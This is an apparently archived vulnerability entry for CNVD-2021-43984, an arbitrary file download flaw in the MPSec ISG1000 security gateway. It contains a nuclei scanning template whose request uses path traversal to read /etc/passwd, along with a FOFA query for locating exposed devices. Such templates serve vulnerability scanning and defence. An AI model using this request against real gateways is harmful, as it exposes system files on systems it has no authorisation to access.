---
title: 'CNVD-2021-43984: MPSec ISG1000 Security Gateway - Arbitrary File Download'
cve: ''
severity: 高危
type: ''
vendor: ''
product: MPSec ISG1000 Security Gateway
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-43984.yaml
biupoc_url: https://poc.biu.life/ti/DElDH-s5-3TyWS20rofDJr-XLJ2WcfSNcY1kc8xt2ZfzJ2t3gStlxAnDdxI45HbKk_-1zZw427kuH9h-i9idUrqeiRAiBqSCEljLpQXvoVh-i3Y41O-KiHr7SQ5lcZY
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-43984
- https://avd.aliyun.com/detail?id=AVD-2021-890036
- https://github.com/MY0723/goby-poc/blob/goby-poc/MPSec_ISG1000_Gateway_Filedownload_CNVD_2021_43984.json
- https://zone.ci/aliyun/ali_nonvd/245161.html
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
- https://medium.com/@eabubakr21/how-i-got-my-name-featured-on-nebraska-university-hall-of-fame-fdb1c16fc0f7
- https://zone.ci/e/tags/?tagname=CNVD-2021-43984
---

# CNVD-2021-43984: MPSec ISG1000 Security Gateway - Arbitrary File Download

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DElDH-s5-3TyWS20rofDJr-XLJ2WcfSNcY1kc8xt2ZfzJ2t3gStlxAnDdxI45HbKk_-1zZw427kuH9h-i9idUrqeiRAiBqSCEljLpQXvoVh-i3Y41O-KiHr7SQ5lcZY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MPSec ISG1000 Security Gateway
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The MPSec ISG1000 safety gateway at MP Communications Technology Co., Ltd. has any file download loophole, and attackers can use the loophole to obtain sensitive information.

## PoC

```yaml
id: CNVD-2021-43984

info:
  name: MPSec ISG1000 Security Gateway - Arbitrary File Download
  author: DhiyaneshDk
  severity: high
  description: |
    The MPSec ISG1000 safety gateway at MP Communications Technology Co., Ltd. has any file download loophole, and attackers can use the loophole to obtain sensitive information.
  reference:
    - https://www.cnvd.org.cn/flaw/show/CNVD-2021-43984
    - https://github.com/chaitin/xray/blob/master/pocs/mpsec-isg1000-file-read.yml
  metadata:
    verified: true
    max-request: 1
    fofa-query: "迈普通信技术股份有限公司"
  tags: cnvd2021,cnvd,mpsec,maipu,lfi,isg,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/webui/?g=sys_dia_data_down&file_name=../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - "text/plain"
          - "USGSESSID="
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100ee24be83934d9432cb30226e8e12f5576751f1aca1d677be810ad8577c7f3e43022045d6ceb274e68dfd00ce766dafd3c5a5ef251caa752acd0ffeb84da86af94099:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2021-43984-mpsec-isg1000-security-gateway-arbitrary-file-download.yaml`](../../pocs/2025/2025_cnvd-2021-43984-mpsec-isg1000-security-gateway-arbitrary-file-download.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-43984.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-43984
- https://avd.aliyun.com/detail?id=AVD-2021-890036
- https://github.com/MY0723/goby-poc/blob/goby-poc/MPSec_ISG1000_Gateway_Filedownload_CNVD_2021_43984.json
- https://zone.ci/aliyun/ali_nonvd/245161.html
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
- https://medium.com/@eabubakr21/how-i-got-my-name-featured-on-nebraska-university-hall-of-fame-fdb1c16fc0f7
- https://zone.ci/e/tags/?tagname=CNVD-2021-43984
